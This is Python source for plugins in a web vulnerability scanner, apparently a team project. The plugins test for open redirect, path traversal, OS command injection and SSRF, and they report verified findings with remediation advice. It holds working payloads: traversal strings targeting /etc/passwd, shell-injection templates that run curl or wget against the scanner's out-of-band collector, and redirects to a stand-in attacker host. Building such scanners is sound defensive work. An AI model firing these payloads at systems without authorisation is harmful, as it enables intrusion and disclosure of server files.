"""More injection / redirection bugs (Member A, Sprint 3, epic E6).

- web.open_redirect  WSTG-CLNT-04  CWE-601
- web.path_traversal WSTG-ATHZ-01  CWE-22
- web.cmdi           WSTG-INPV-12  CWE-78   (in-band proof + blind via OAST)
- web.ssrf           WSTG-INPV-19  CWE-918  (blind via OAST)

Each reports only VERIFIED findings: a deterministic proof (an external host in a
redirect, a real /etc/passwd, an arithmetic result the payload never contained) or
an out-of-band callback our collector actually received.
"""
from __future__ import annotations

import re
import secrets
from urllib.parse import urlsplit

from warden.attack.base import AttackPlugin, Point
from warden.core.http import OutOfScopeError
from warden.core.plugin import Context, FindingOut, PluginMeta, Target, register

EVIL_HOST = "warden-evil.example"


def _ev(resp, note: str) -> dict:
    if resp is None:
        return {"request": "", "response": "", "note": note + " (no response)"}
    req = resp.request
    return {"request": f"{req.method} {req.url}",
            "response": f"HTTP {resp.status_code}\n" + "\n".join(
                f"{k}: {v}" for k, v in list(resp.headers.items())[:12]) + "\n\n" + resp.text[:400],
            "note": note}


# =================================================================== open redirect
REDIRECT_NAMES = {"url", "redirect", "redirect_url", "redir", "redirecturl", "next", "return",
                  "returnurl", "return_to", "returnto", "to", "dest", "destination", "continue",
                  "u", "r", "goto", "out", "link", "target", "forward", "rurl", "location"}
_REDIRECT_PAYLOADS = [f"https://{EVIL_HOST}/", f"//{EVIL_HOST}/", f"https:/{EVIL_HOST}"]
_META_JS = re.compile(r"(?:url=|location(?:\.href)?\s*=\s*['\"]?)\s*(?:https?:)?//" + re.escape(EVIL_HOST), re.I)


@register
class OpenRedirect(AttackPlugin):
    meta = PluginMeta(id="web.open_redirect", name="Open redirect", category="web_vulns",
                      intensity="intrusive", wstg=("WSTG-CLNT-04",),
                      description="A redirect parameter sends the user to an attacker-controlled host.")

    def attack(self, point: Point, ctx: Context) -> list[FindingOut]:
        if point.name.lower() not in REDIRECT_NAMES:
            return []
        for payload in _REDIRECT_PAYLOADS:
            r = self.send(point, payload, ctx, plugin=self.meta.id, follow=False)
            if r is None:
                continue
            loc = r.headers.get("location", "")
            host = (urlsplit(loc).hostname or "")
            if 300 <= r.status_code < 400 and (host == EVIL_HOST or host.endswith("." + EVIL_HOST)):
                return [self._f(point, payload, f"redirect (HTTP {r.status_code}) to Location: {loc}", r)]
            if _META_JS.search(r.text or ""):
                return [self._f(point, payload, "client-side redirect (meta/JS) to the attacker host", r)]
        return []

    def _f(self, point, payload, how, r):
        return FindingOut(
            title=f"Open redirect in '{point.name}'", severity="high", url=point.url, status="verified",
            description=f"{point.method} {point.path_template} - the '{point.name}' parameter "
                        f"(payload '{payload}') causes a {how}. An attacker can craft a link to this trusted "
                        f"site that lands the victim on their own host (phishing, OAuth token theft).",
            remediation="Do not redirect to user-supplied URLs. Use an allow-list of relative paths or a fixed "
                        "map of IDs to destinations; reject absolute/protocol-relative URLs.",
            wstg=list(self.meta.wstg), cwe=[601], owasp=["A01:2021-Broken Access Control"],
            evidence=[_ev(r, f"payload: {payload}")],
            data={"parameter": point.name, "location": point.location, "payload": payload})


# =================================================================== path traversal
FILE_NAMES = {"file", "filename", "path", "page", "template", "doc", "document", "download",
              "img", "image", "load", "read", "include", "view", "dir", "folder", "name",
              "resource", "item", "report", "pdf", "attachment", "src"}
_TRAVERSAL = ["../../../../../../../../etc/passwd", "....//....//....//....//....//etc/passwd",
              "..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd", "/etc/passwd%00.png",
              "..\\..\\..\\..\\..\\..\\windows\\win.ini"]
_PASSWD = re.compile(r"root:.*?:0:0:", re.S)
_WININI = re.compile(r"\[(?:extensions|fonts|mci extensions)\]|for 16-bit app support", re.I)


@register
class PathTraversal(AttackPlugin):
    meta = PluginMeta(id="web.path_traversal", name="Path traversal / LFI", category="web_vulns",
                      intensity="intrusive", wstg=("WSTG-ATHZ-01",),
                      description="A file parameter reads files outside the intended directory.")

    def attack(self, point: Point, ctx: Context) -> list[FindingOut]:
        if point.location != "path" and point.name.lower() not in FILE_NAMES:
            return []
        for payload in _TRAVERSAL:
            r = self.send(point, payload, ctx, plugin=self.meta.id)
            if r is None:
                continue
            m = _PASSWD.search(r.text) or _WININI.search(r.text)
            if m:
                target_file = "/etc/passwd" if _PASSWD.search(r.text) else "windows/win.ini"
                return [FindingOut(
                    title=f"Path traversal in '{point.name}'", severity="high", url=point.url, status="verified",
                    description=f"{point.method} {point.path_template} - the '{point.name}' parameter read "
                                f"{target_file} with payload '{payload}' (matched '{m.group(0)[:40]}').",
                    remediation="Resolve the canonical path and confirm it stays within an allowed base "
                                "directory; reject '..', null bytes and absolute paths; prefer an ID->file map.",
                    wstg=list(self.meta.wstg), cwe=[22], owasp=["A01:2021-Broken Access Control"],
                    evidence=[_ev(r, f"payload: {payload}")],
                    data={"parameter": point.name, "location": point.location, "payload": payload,
                          "file": target_file})]
        return []


# =================================================================== OAST mixin
class _OastAttack(AttackPlugin):
    """AttackPlugin that owns a local OAST collector for the duration of the run."""

    def run(self, target: Target, ctx: Context):
        host = ctx.__dict__.get("_oast_host", "127.0.0.1")
        public = ctx.__dict__.get("_oast_public_host", host)
        self._oast = None
        try:
            from warden.attack.oast import LocalOASTCollector
            self._oast = LocalOASTCollector(host=host, public_host=public)
            self._oast.__enter__()
        except Exception:
            self._oast = None
        try:
            return super().run(target, ctx)
        finally:
            if self._oast is not None:
                try:
                    self._oast.stop()
                except Exception:
                    pass


# =================================================================== command injection
_CMDI_NAMES_SKIP: set = set()        # try every param (command injection hides anywhere)


@register
class Cmdi(_OastAttack):
    meta = PluginMeta(id="web.cmdi", name="OS command injection", category="web_vulns",
                      intensity="intrusive", wstg=("WSTG-INPV-12",),
                      description="OS command injection, proven by arithmetic output or an out-of-band callback.")

    def attack(self, point: Point, ctx: Context) -> list[FindingOut]:
        # (1) in-band: run `expr A + B`; the SUM is not in the payload, so seeing it = execution
        a, b = secrets.randbelow(90000) + 10000, secrets.randbelow(90000) + 10000
        expected = str(a + b)
        for tmpl in (f"; expr {a} + {b}", f"| expr {a} + {b}", f"$(expr {a} + {b})",
                     f"`expr {a} + {b}`", f"& set /a {a}+{b}"):
            r = self.send(point, "warden" + tmpl, ctx, plugin=self.meta.id)
            if r is not None and expected in r.text:
                return [self._f(point, "warden" + tmpl, "in-band",
                                f"the command 'expr {a} + {b}' ran: its result {expected} (which is not part "
                                f"of the payload) appeared in the response.", [_ev(r, f"payload: warden{tmpl}")])]
        # (2) blind: make the target call our OAST collector
        if self._oast is not None:
            token, url = self._oast.token()
            for tmpl in (f"; curl -s {url}", f"| curl -s {url}", f"$(curl -s {url})",
                         f"`wget -qO- {url}`", f"& curl {url}"):
                self.send(point, "warden" + tmpl, ctx, plugin=self.meta.id)
            if self._oast.received(token, wait=4):
                hit = self._oast.hits(token)[0]
                return [self._f(point, f"curl {url}", "blind (OAST)",
                                f"the target fetched our out-of-band collector (callback from {hit.source_ip}, "
                                f"{hit.method} {hit.path}). Blind OS command injection.",
                                [{"request": f"{point.method} {point.label()} with ; curl {url}",
                                  "response": f"OAST hit: {hit.method} {hit.path} from {hit.source_ip}",
                                  "note": "out-of-band proof"}])]
        return []

    def _f(self, point, payload, technique, desc, evidence):
        return FindingOut(
            title=f"OS command injection in '{point.name}' ({technique})", severity="critical",
            url=point.url, status="verified",
            description=f"{point.method} {point.path_template} - {desc}",
            remediation="Never pass user input to a shell. Use the language's process API with an argument "
                        "array (no shell=True), validate against an allow-list, and drop shell metacharacters.",
            wstg=list(self.meta.wstg), cwe=[78], owasp=["A03:2021-Injection"],
            evidence=evidence,
            data={"parameter": point.name, "location": point.location, "technique": technique, "payload": payload})


# =================================================================== SSRF
SSRF_NAMES = {"url", "uri", "link", "src", "source", "target", "dest", "destination", "redirect",
              "callback", "webhook", "host", "domain", "feed", "load", "fetch", "proxy", "to",
              "next", "reference", "ref", "open", "image", "img", "file", "path", "data", "u", "site"}


@register
class Ssrf(_OastAttack):
    meta = PluginMeta(id="web.ssrf", name="Server-Side Request Forgery (SSRF)", category="web_vulns",
                      intensity="intrusive", wstg=("WSTG-INPV-19",),
                      description="The server fetches an attacker-chosen URL, proven by an out-of-band callback.")

    def attack(self, point: Point, ctx: Context) -> list[FindingOut]:
        if self._oast is None or point.name.lower() not in SSRF_NAMES:
            return []
        token, url = self._oast.token()
        for value in (url, f"http://{self._oast.public_host}:{self._oast.port}/{token}"):
            r = self.send(point, value, ctx, plugin=self.meta.id)
            if r is not None and "warden-oast" in (r.text or ""):   # in-band SSRF (response shows our body)
                return [self._f(point, value, "in-band",
                                "the response contained our collector's body: the server fetched our URL.",
                                [_ev(r, f"payload: {value}")])]
        if self._oast.received(token, wait=4):
            hit = self._oast.hits(token)[0]
            return [self._f(point, url, "blind (OAST)",
                            f"the server called our out-of-band collector (callback from {hit.source_ip}, "
                            f"{hit.method} {hit.path}).",
                            [{"request": f"{point.method} {point.label()} with {url}",
                              "response": f"OAST hit: {hit.method} {hit.path} from {hit.source_ip}",
                              "note": "out-of-band proof"}])]
        return []

    def _f(self, point, payload, technique, desc, evidence):
        return FindingOut(
            title=f"SSRF in '{point.name}' ({technique})", severity="high", url=point.url, status="verified",
            description=f"{point.method} {point.path_template} - {desc}",
            remediation="Do not fetch user-supplied URLs. Use an allow-list of hosts/schemes, resolve and "
                        "re-check the IP (block private/link-local ranges), and disable redirects.",
            wstg=list(self.meta.wstg), cwe=[918], owasp=["A10:2021-Server-Side Request Forgery"],
            evidence=evidence,
            data={"parameter": point.name, "location": point.location, "technique": technique, "payload": payload})
